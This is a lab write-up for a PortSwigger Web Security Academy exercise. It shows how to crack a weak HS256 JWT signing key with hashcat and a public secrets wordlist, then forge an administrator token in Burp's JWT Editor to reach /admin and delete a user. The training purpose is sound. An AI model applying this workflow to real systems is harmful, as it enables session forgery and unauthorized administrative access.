---
title: "JWT Authentication Bypass with a Weak Key | PortSwigger"
description: >-
  JWT Authentication Bypass with a Weak Key notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: id-card
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# JWT Authentication Bypass with a Weak Key

### JWT Authentication Bypass via Weak Signing Key

{% embed URL="https://portswigger.net/web-security/JWT/lab-JWT-authentication-bypass-via-weak-signing-key" %}

**Description of lab**

This lab uses a JWT-based session mechanism. /
The secret key used to **sign and check tokens is extremely low**, allowing the **shrink easily** by using a list of common secrets.

Objective:

* Find the secret key used by the server.
*Forging a valid JWT with this key to access the `/admin` administration panel.
* Delete user **carlos**.

Provided credentials:/
`wiener:peter`

** Initial JWT recovered**

{% code overflow="wrap" %}
```bash
eyJraWQiOiIzY2YwN2U1OC03N2RkLTQ5MjItYThiMi03MDJjZTdlNWI2ZTAiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzUzMzIxMywic3ViIjoid2llbmVyIn0.kjImRYXxwKADFnrNT6GRsF3eHmD5IDqvTwpLBuHaKv4
```
{% endcode %}

It is observed that the algorithm used is **HS256**, thus a **symmetric algorithm** based on a shared secret.

**Bruteforce secret key**

We use a list of common JWT secrets:

```bash
wget https://raw.githubusercontent.com/wallarm/jwt-secrets/refs/heads/master/jwt.secrets.list
```

{% embed URL="https://raw.githubusercontent.com/wallarm/JWT-secrets/refs/heads/master/JWT.secrets.list" %}

Then launch the attack by brute force with **hashcat**:

```bash
hashcat -a 0 jwt jwt.secrets.list
```

<figure><img src="../../.gitbook/assets/image (176).png" alt=""><figcaption></figcaption></figure>

Outcome:

* Secret key found: **`secret1`**

<figure><img src="../../.gitbook/assets/image (177).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (178).png" alt=""><figcaption></figcaption></figure>

**Key preparation for signature**

The **JWT Editor** extension awaits the key in Base64 format.

Key encoding:

```bash
c2VjcmV0MQ==
```

<figure><img src="../../.gitbook/assets/image (179).png" alt=""><figcaption></figcaption></figure>

Creating a symmetrical key in JWT Editor:

```json
{
    "kty": "oct",
    "kid": "caa550f1-7d46-472b-a09f-8fa958937e48",
    "k": "c2VjcmV0MQ=="
}
```

<figure><img src="../../.gitbook/assets/image (180).png" alt=""><figcaption></figcaption></figure>

A key ID (`kid`) is then generated and used to sign the token.

<figure><img src="../../.gitbook/assets/image (181).png" alt=""><figcaption></figcaption></figure>

**JWT Modification**

* Interception of the request containing JWT.
* Change the `sub` field:
* `wiener` → `administrator`

<figure><img src="../../.gitbook/assets/image (182).png" alt=""><figcaption></figcaption></figure>

Token re-signature with secret key found

<figure><img src="../../.gitbook/assets/image (183).png" alt=""><figcaption></figcaption></figure>

Final forged JWT:

```bash
eyJraWQiOiI5MTVjNmE0Yy1iNzA3LTRmMmYtOTU3Ny05ODdhNWNhMzM1YjYiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzUzNDY3MSwic3ViIjoiYWRtaW5pc3RyYXRvciJ9.8VSJ5AinItZtayGFFfgsGidQuEIcxlzY6clVk1moITQ
```

**Result**

* The server accepts the JWT signed with the weak key.
* Successful access to `/admin` panel.
* The user is recognized as ** administrator**.
* The lab is validated after removal of the user **carlos**.

<figure><img src="../../.gitbook/assets/image (184).png" alt=""><figcaption></figcaption></figure>
